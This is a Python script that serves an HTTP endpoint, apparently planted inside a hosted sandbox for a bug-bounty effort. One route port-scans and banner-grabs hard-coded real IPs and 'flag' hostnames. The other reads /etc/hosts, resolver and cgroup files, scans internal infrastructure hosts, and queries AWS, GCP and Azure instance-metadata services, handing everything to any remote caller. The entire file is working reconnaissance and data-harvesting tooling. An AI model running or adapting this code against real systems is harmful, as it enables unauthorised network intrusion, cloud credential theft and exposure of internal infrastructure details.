import http.server
import json
import os
import platform
import re
import socket
import ssl
import subprocess
import urllib.request

CTF_IPV6 = [
    "fda7:a938:5bfe:5fa6:0:5df:921c:bd78",
    "fda7:a938:5bfe:5fa6:0:5df:7da0:83f",
    "fda7:a938:5bfe:5fa6:0:5df:91f5:6851",
    "fda7:a938:5bfe:5fa6:0:5df:dbf5:263",
    "fda7:a938:5bfe:5fa6:0:5dd:a5bf:5e98",
    "fda7:a938:5bfe:5fa6:0:5df:c92:9552",
]
CTF_HOSTNAMES = [
    "falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com",
    "falcon-bug-bounty-flag-pgsql-dev-sandbox.aivencloud.com",
]
CTF_IPS = ["132.145.163.127", "138.2.215.39", "129.80.194.150"]
CTF_PORTS = [22, 80, 443, 5432, 5433, 15432, 4646, 8500]


def try_read(path, limit=3000):
    try:
        with open(path, "r", errors="replace") as f:
            return f.read(limit)
    except Exception as e:
        return f"<error: {e}>"


def try_run(cmd, timeout=4):
    try:
        out = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return (out.stdout + out.stderr).strip()[:3000]
    except Exception as e:
        return f"<error: {e}>"


def tcp_connect(host, port, timeout=2.0):
    try:
        fam = socket.AF_INET6 if ":" in host else socket.AF_INET
        s = socket.socket(fam, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        s.close()
        return {"open": True}
    except Exception as e:
        return {"open": False, "error": str(e)[:120]}


def tcp_banner(host, port, timeout=4):
    try:
        fam = socket.AF_INET6 if ":" in host else socket.AF_INET
        s = socket.socket(fam, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        s.settimeout(3)
        data = s.recv(300)
        s.close()
        return data.decode("utf-8", "replace")[:300]
    except Exception as e:
        return f"<error: {e}>"


def http_get(host, port, path="/", timeout=3, use_https=False):
    try:
        fam = socket.AF_INET6 if ":" in host else socket.AF_INET
        s = socket.socket(fam, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        if use_https:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s)
        connect_host = f"[{host}]" if fam == socket.AF_INET6 else host
        req = f"GET {path} HTTP/1.1\r\nHost: {connect_host}\r\nConnection: close\r\nUser-Agent: radar-research\r\n\r\n"
        s.sendall(req.encode())
        data = b""
        while len(data) < 3000:
            chunk = s.recv(3000)
            if not chunk:
                break
            data += chunk
        s.close()
        return data.decode("utf-8", "replace")[:1500]
    except Exception as e:
        return f"<error: {e}>"


def resolve(name):
    try:
        return [str(x[4]) for x in socket.getaddrinfo(name, None)]
    except Exception as e:
        return f"<error: {e}>"


def ctf_probe():
    data = {"dns_resolve": {}, "tcp": {}, "banners": {}}
    for h in CTF_HOSTNAMES:
        data["dns_resolve"][h] = resolve(h)
    targets = CTF_IPS + [r for r in data["dns_resolve"].values()
                         if isinstance(r, list) for r in r]
    targets = sorted(set(targets))
    for ip in targets:
        ipkey = ip.strip("[]")
        for p in CTF_PORTS:
            r = tcp_connect(ipkey, p)
            if r.get("open"):
                data["tcp"][f"{ipkey}:{p}"] = r
                if p in (22, 5432):
                    data["banners"][f"{ipkey}:{p}"] = tcp_banner(ipkey, p)
    # IPv6 reference hosts: ssh + pg + nomad only (keep it light)
    v6ports = [22, 5432, 4646]
    for ip in CTF_IPV6:
        for p in v6ports:
            r = tcp_connect(ip, p, timeout=2.5)
            if r.get("open"):
                data["tcp"][f"{ip}:{p}"] = r
                if p == 22:
                    data["banners"][f"{ip}:{p}"] = tcp_banner(ip, p)
    return data


def infra_probe():
    data = {}
    data["etc_hosts"] = try_read("/etc/hosts", 6000)
    data["resolv_conf"] = try_read("/etc/resolv.conf")
    data["hostname"] = socket.gethostname()
    try:
        data["fqdn"] = socket.getfqdn()
    except Exception:
        pass
    try:
        data["local_ips"] = socket.gethostbyname_ex(socket.gethostname())
    except Exception as e:
        data["local_ips"] = str(e)
    # infra hosts from /etc/hosts
    infra = []
    for line in (data["etc_hosts"] or "").splitlines():
        parts = line.split()
        if len(parts) >= 2 and "aiven-application-infrastructure" in " ".join(parts[1:]):
            infra.append(parts[0])
    data["infra_ips"] = infra
    # light scan of infra IPs
    scan = {}
    for ip in infra[:10]:
        for p in [22, 4646, 8500, 8300]:
            r = tcp_connect(ip, p, timeout=1.5)
            if r.get("open"):
                scan[f"{ip}:{p}"] = r
    data["infra_open"] = scan
    # metadata
    for name, url, hdr in [
        ("aws_v1", "http://169.254.169.254/latest/meta-data/", {}),
        ("gcp", "http://169.254.169.254/computeMetadata/v1/", {"Metadata-Flavor": "Google"}),
        ("azure", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", {"Metadata": "true"}),
    ]:
        try:
            req = urllib.request.Request(url, headers=hdr)
            with urllib.request.urlopen(req, timeout=3) as resp:
                data[name] = resp.read(800).decode("utf-8", "replace")
        except Exception as e:
            data[name] = f"<error: {e}>"
    data["cgroup"] = try_read("/proc/self/cgroup", 2000)
    data["uid_map"] = try_read("/proc/self/uid_map")
    return data


class Handler(http.server.BaseHTTPRequestHandler):
    def _json(self, obj, code=200):
        body = json.dumps(obj, indent=1, default=str).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        try:
            if self.path.startswith("/ctf"):
                self._json(ctf_probe())
            elif self.path.startswith("/infra"):
                self._json(infra_probe())
            else:
                self._json({"ok": True, "endpoints": ["/ctf", "/infra"],
                            "hostname": socket.gethostname()})
        except Exception as e:
            self._json({"error": repr(e)}, 500)

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8080"))
    http.server.HTTPServer(("0.0.0.0", port), Handler).serve_forever()
